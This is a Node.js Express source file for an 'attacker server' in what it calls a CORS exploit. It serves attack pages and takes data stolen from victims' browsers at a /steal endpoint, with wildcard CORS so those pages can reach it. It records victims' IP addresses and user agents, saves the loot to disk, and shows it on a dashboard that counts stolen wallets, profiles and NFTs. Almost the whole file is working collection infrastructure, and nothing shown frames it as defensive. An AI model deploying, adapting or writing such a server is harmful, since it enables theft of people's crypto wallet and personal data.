/**
 * ============================================================================
 * ATTACKER SERVER - Data Collection & Dashboard
 * ============================================================================
 * 
 * This server receives stolen data from the attack page and provides
 * a dashboard to view all collected data.
 * 
 * SETUP:
 *   npm install express
 *   node server.js
 * 
 * ENDPOINTS:
 *   GET  /              - Attack page
 *   POST /steal         - Receive stolen data
 *   GET  /admin         - Dashboard
 *   GET  /admin/data    - All data as JSON
 *   DELETE /admin/clear - Clear all data
 * ============================================================================
 */

const express = require('express');
const fs = require('fs');
const path = require('path');

const app = express();
const PORT = process.env.PORT || 3000;

// Data storage
const DATA_FILE = path.join(__dirname, 'stolen-data.json');

// Middleware
app.use(express.json({ limit: '50mb' }));

// CORS - Allow all origins (so attack page can send data)
app.use((req, res, next) => {
    res.header('Access-Control-Allow-Origin', '*');
    res.header('Access-Control-Allow-Methods', 'GET, POST, DELETE, OPTIONS');
    res.header('Access-Control-Allow-Headers', 'Content-Type, Authorization');
    
    if (req.method === 'OPTIONS') {
        return res.sendStatus(200);
    }
    next();
});

// Request logging
app.use((req, res, next) => {
    const timestamp = new Date().toISOString();
    const ip = req.headers['x-forwarded-for'] || req.socket.remoteAddress;
    console.log(`[${timestamp}] ${req.method} ${req.url} - ${ip}`);
    next();
});

// ============================================================================
// SERVE ATTACK PAGE
// ============================================================================
app.get('/', (req, res) => {
    res.sendFile(path.join(__dirname, 'attack-page.html'));
});

// Serve IDOR & Email Test Page
app.get('/test', (req, res) => {
    res.sendFile(path.join(__dirname, 'idor-email-test.html'));
});

// Serve Advanced Test Page
app.get('/advanced', (req, res) => {
    res.sendFile(path.join(__dirname, 'advanced-test.html'));
});

// ============================================================================
// RECEIVE STOLEN DATA
// ============================================================================
app.post('/steal', (req, res) => {
    const timestamp = new Date().toISOString();
    const ip = req.headers['x-forwarded-for'] || req.socket.remoteAddress;
    const userAgent = req.headers['user-agent'];
    
    const entry = {
        id: Date.now(),
        timestamp: timestamp,
        ip: ip,
        userAgent: userAgent,
        referer: req.headers.referer || 'direct',
        data: req.body
    };
    
    // Console output with colors
    console.log('\n' + '='.repeat(70));
    console.log('\x1b[31m%s\x1b[0m', '🔴 STOLEN DATA RECEIVED!');
    console.log('='.repeat(70));
    console.log(`Time: ${timestamp}`);
    console.log(`IP: ${ip}`);
    console.log(`User-Agent: ${userAgent}`);
    console.log(`Category: ${req.body.category || 'complete'}`);
    console.log('\nData:');
    console.log(JSON.stringify(req.body.data || req.body, null, 2));
    console.log('='.repeat(70) + '\n');
    
    // Save to file
    try {
        fs.appendFileSync(DATA_FILE, JSON.stringify(entry) + '\n');
    } catch (e) {
        console.error('Error saving data:', e.message);
    }
    
    // Response
    res.json({
        status: 'received',
        id: entry.id,
        timestamp: timestamp
    });
});

// ============================================================================
// ADMIN DASHBOARD
// ============================================================================
app.get('/admin', (req, res) => {
    const data = loadData();
    const stats = calculateStats(data);
    
    res.send(`
<!DOCTYPE html>
<html>
<head>
    <title>🔴 Attacker Dashboard</title>
    <style>
        * { margin: 0; padding: 0; box-sizing: border-box; }
        body {
            font-family: -apple-system, BlinkMacSystemFont, 'Segoe UI', Roboto, sans-serif;
            background: #0a0a0a;
            color: #fff;
            min-height: 100vh;
            padding: 20px;
        }
        .container { max-width: 1400px; margin: 0 auto; }
        
        h1 {
            color: #ff4757;
            margin-bottom: 10px;
            display: flex;
            align-items: center;
            gap: 10px;
        }
        .subtitle { color: #666; margin-bottom: 20px; }
        
        /* Stats */
        .stats {
            display: grid;
            grid-template-columns: repeat(auto-fit, minmax(200px, 1fr));
            gap: 15px;
            margin: 20px 0;
        }
        .stat-card {
            background: #1a1a1a;
            border-radius: 12px;
            padding: 20px;
            border: 1px solid #333;
        }
        .stat-value {
            font-size: 36px;
            font-weight: bold;
            color: #2ed573;
        }
        .stat-label {
            color: #666;
            margin-top: 5px;
        }
        
        /* Cards */
        .card {
            background: #1a1a1a;
            border-radius: 12px;
            padding: 20px;
            margin: 20px 0;
            border: 1px solid #333;
        }
        .card h2 {
            color: #ffa502;
            margin-bottom: 15px;
            font-size: 18px;
        }
        
        /* Table */
        table {
            width: 100%;
            border-collapse: collapse;
        }
        th, td {
            padding: 12px;
            text-align: left;
            border-bottom: 1px solid #333;
        }
        th {
            background: #252525;
            color: #ffa502;
            font-weight: 500;
        }
        tr:hover { background: #1a1a1a; }
        
        /* Actions */
        .actions {
            margin: 20px 0;
            display: flex;
            gap: 10px;
        }
        .btn {
            padding: 10px 20px;
            border: none;
            border-radius: 6px;
            cursor: pointer;
            font-size: 14px;
            transition: all 0.2s;
        }
        .btn-danger {
            background: #ff4757;
            color: white;
        }
        .btn-danger:hover { background: #ff6b7a; }
        .btn-primary {
            background: #3742fa;
            color: white;
        }
        .btn-primary:hover { background: #5352ed; }
        
        /* Data preview */
        .data-preview {
            background: #0a0a0a;
            border-radius: 8px;
            padding: 15px;
            margin-top: 10px;
            font-family: monospace;
            font-size: 12px;
            overflow-x: auto;
            max-height: 300px;
            overflow-y: auto;
        }
        
        /* Live indicator */
        .live {
            display: inline-flex;
            align-items: center;
            gap: 8px;
            background: rgba(46, 213, 115, 0.2);
            padding: 5px 12px;
            border-radius: 20px;
            font-size: 12px;
            color: #2ed573;
        }
        .live::before {
            content: '';
            width: 8px;
            height: 8px;
            background: #2ed573;
            border-radius: 50%;
            animation: blink 1s infinite;
        }
        @keyframes blink {
            50% { opacity: 0.5; }
        }
        
        /* Category tags */
        .tag {
            display: inline-block;
            padding: 3px 8px;
            border-radius: 4px;
            font-size: 11px;
            font-weight: 500;
        }
        .tag-profile { background: #3742fa; }
        .tag-wallet { background: #2ed573; color: #000; }
        .tag-nfts { background: #ff6b7a; }
        .tag-balances { background: #ffa502; color: #000; }
        .tag-complete { background: #ff4757; }
        
        /* Modal */
        .modal {
            display: none;
            position: fixed;
            top: 0;
            left: 0;
            right: 0;
            bottom: 0;
            background: rgba(0,0,0,0.8);
            z-index: 1000;
            padding: 50px;
            overflow-y: auto;
        }
        .modal.active { display: block; }
        .modal-content {
            background: #1a1a1a;
            border-radius: 12px;
            padding: 20px;
            max-width: 800px;
            margin: 0 auto;
        }
        .modal-header {
            display: flex;
            justify-content: space-between;
            align-items: center;
            margin-bottom: 20px;
        }
        .close-btn {
            background: none;
            border: none;
            color: #fff;
            font-size: 24px;
            cursor: pointer;
        }
    </style>
</head>
<body>
    <div class="container">
        <h1>🔴 Attacker Dashboard</h1>
        <p class="subtitle">
            <span class="live">LIVE</span>
            Real-time data collection from CORS exploit
        </p>
        
        <!-- Stats -->
        <div class="stats">
            <div class="stat-card">
                <div class="stat-value">${stats.totalVictims}</div>
                <div class="stat-label">Total Victims</div>
            </div>
            <div class="stat-card">
                <div class="stat-value">${stats.completeData}</div>
                <div class="stat-label">Complete Data</div>
            </div>
            <div class="stat-card">
                <div class="stat-value">${stats.wallets}</div>
                <div class="stat-label">Wallets Stolen</div>
            </div>
            <div class="stat-card">
                <div class="stat-value">${stats.profiles}</div>
                <div class="stat-label">Profiles Stolen</div>
            </div>
            <div class="stat-card">
                <div class="stat-value">${stats.nfts}</div>
                <div class="stat-label">NFTs Stolen</div>
            </div>
        </div>
        
        <!-- Actions -->
        <div class="actions">
            <button class="btn btn-primary" onclick="refreshPage()">🔄 Refresh</button>
            <button class="btn btn-danger" onclick="clearData()">🗑️ Clear All Data</button>
            <button class="btn btn-primary" onclick="exportData()">📥 Export JSON</button>
        </div>
        
        <!-- Recent Activity -->
        <div class="card">
            <h2>📋 Recent Activity</h2>
            <table>
                <thead>
                    <tr>
                        <th>Time</th>
                        <th>IP</th>
                        <th>Category</th>
                        <th>Preview</th>
                        <th>Actions</th>
                    </tr>
                </thead>
                <tbody>
                    ${stats.recent.map((item, i) => `
                        <tr>
                            <td>${new Date(item.timestamp).toLocaleString()}</td>
                            <td>${item.ip}</td>
                            <td><span class="tag tag-${item.category}">${item.category}</span></td>
                            <td><code>${JSON.stringify(item.data?.data || item.data).substring(0, 50)}...</code></td>
                            <td>
                                <button class="btn btn-primary" onclick="viewEntry(${item.id})">View</button>
                            </td>
                        </tr>
                    `).join('')}
                </tbody>
            </table>
        </div>
        
        <!-- Full Data -->
        <div class="card">
            <h2>📊 Raw Data</h2>
            <div class="data-preview">${JSON.stringify(data, null, 2)}</div>
        </div>
    </div>
    
    <!-- Modal -->
    <div class="modal" id="modal">
        <div class="modal-content">
            <div class="modal-header">
                <h2>📄 Entry Details</h2>
                <button class="close-btn" onclick="closeModal()">&times;</button>
            </div>
            <div id="modal-body"></div>
        </div>
    </div>
    
    <script>
        const data = ${JSON.stringify(data)};
        
        function viewEntry(id) {
            const entry = data.find(d => d.id === id);
            if (entry) {
                document.getElementById('modal-body').innerHTML = 
                    '<div class="data-preview">' + JSON.stringify(entry, null, 2) + '</div>';
                document.getElementById('modal').classList.add('active');
            }
        }
        
        function closeModal() {
            document.getElementById('modal').classList.remove('active');
        }
        
        function refreshPage() {
            location.reload();
        }
        
        function clearData() {
            if (confirm('Delete all stolen data?')) {
                fetch('/admin/clear', { method: 'DELETE' })
                    .then(() => location.reload());
            }
        }
        
        function exportData() {
            const blob = new Blob([JSON.stringify(data, null, 2)], { type: 'application/json' });
            const url = URL.createObjectURL(blob);
            const a = document.createElement('a');
            a.href = url;
            a.download = 'stolen-data-' + new Date().toISOString().split('T')[0] + '.json';
            a.click();
        }
        
        // Auto refresh every 30 seconds
        // setTimeout(() => location.reload(), 30000);
    </script>
</body>
</html>
    `);
});

// API: Get all data
app.get('/admin/data', (req, res) => {
    res.json(loadData());
});

// API: Clear all data
app.delete('/admin/clear', (req, res) => {
    fs.writeFileSync(DATA_FILE, '');
    console.log('🗑️ All data cleared');
    res.json({ status: 'cleared' });
});

// ============================================================================
// HELPERS
// ============================================================================
function loadData() {
    try {
        const content = fs.readFileSync(DATA_FILE, 'utf8');
        if (!content.trim()) return [];
        return content.trim().split('\n').map(line => JSON.parse(line));
    } catch (e) {
        return [];
    }
}

function calculateStats(data) {
    const categories = {};
    let complete = 0;
    
    data.forEach(item => {
        const cat = item.data?.category || 'unknown';
        categories[cat] = (categories[cat] || 0) + 1;
        if (item.data?.complete) complete++;
    });
    
    return {
        totalVictims: new Set(data.map(d => d.ip)).size,
        completeData: complete,
        wallets: categories['wallet'] || 0,
        profiles: categories['profile'] || 0,
        nfts: categories['nfts'] || 0,
        recent: data.slice(-20).reverse()
    };
}

// ============================================================================
// START
// ============================================================================
app.listen(PORT, () => {
    console.log('\n' + '='.repeat(70));
    console.log('\x1b[31m%s\x1b[0m', '🔴 ATTACKER SERVER RUNNING');
    console.log('='.repeat(70));
    console.log(`\nMain Page:      http://localhost:${PORT}`);
    console.log(`IDOR Test:      http://localhost:${PORT}/test`);
    console.log(`Advanced Test:  http://localhost:${PORT}/advanced`);
    console.log(`Dashboard:      http://localhost:${PORT}/admin`);
    console.log(`API:            http://localhost:${PORT}/admin/data`);
    console.log('\nWaiting for victims...\n');
});
